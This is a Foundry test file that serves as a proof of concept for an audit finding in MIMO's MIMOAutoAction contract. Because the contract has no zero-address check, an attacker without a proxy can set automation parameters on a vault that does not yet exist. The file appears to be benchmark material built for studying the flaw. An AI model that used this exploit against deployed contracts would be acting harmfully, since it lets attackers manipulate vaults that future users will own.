// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-08-mimo__H2
// Bug: MIMOAutoAction.setAutomation compares mimoProxy == vaultOwner without checking vaultOwner != address(0), so a user without a proxy can set automation for a non-existent future vaultId.
// Test shows an unprivileged attacker without a proxy calling setAutomation for an uncreated vaultId=42 and persisting automation parameters.
pragma solidity 0.8.10;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2022-08-mimo/H2_MIMOAutoAction/MIMOAutoAction.sol";

contract MockVaultsData {
    function vaultOwner(uint256) external pure returns (address) {
        return address(0);
    }
}

contract MockConfig {
    function collateralMinCollateralRatio(address) external pure returns (uint256) {
        return 1.5e18;
    }
}

contract MockAddressProvider {
    MockVaultsData public vaultsData;
    MockConfig public config;

    constructor() {
        vaultsData = new MockVaultsData();
        config = new MockConfig();
    }
}

contract MockProxyRegistry {
    function getCurrentProxy(address) external pure returns (address) {
        return address(0);
    }
}

contract MIMOAutoAction_poc is Test {
    MIMOAutoAction autoAction;
    MockAddressProvider provider;
    MockProxyRegistry registry;
    address attacker = address(0xBEEF);

    function setUp() public {
        provider = new MockAddressProvider();
        registry = new MockProxyRegistry();
        autoAction = new MIMOAutoAction(
            IAddressProvider(address(provider)),
            IMIMOProxyRegistry(address(registry))
        );
    }

    function test_setAutomation_nonExistentVault() public {
        uint256 futureVaultId = 42;
        assertEq(provider.vaultsData().vaultOwner(futureVaultId), address(0));
        assertEq(registry.getCurrentProxy(attacker), address(0));
        assertFalse(autoAction.getAutomatedVault(futureVaultId).isAutomated);

        IMIMOAutoAction.AutomatedVault memory params = IMIMOAutoAction.AutomatedVault({
            isAutomated: true,
            toCollateral: address(0x1111),
            allowedVariation: 0.05e18,
            targetRatio: 2e18,
            triggerRatio: 1.6e18,
            mcrBuffer: 0.1e18,
            fixedFee: 1e18,
            varFee: 0.01e18
        });

        vm.prank(attacker);
        autoAction.setAutomation(futureVaultId, params);

        IMIMOAutoAction.AutomatedVault memory stored = autoAction.getAutomatedVault(futureVaultId);
        assertTrue(stored.isAutomated);
        assertEq(stored.toCollateral, address(0x1111));
        assertEq(stored.targetRatio, 2e18);
    }
}
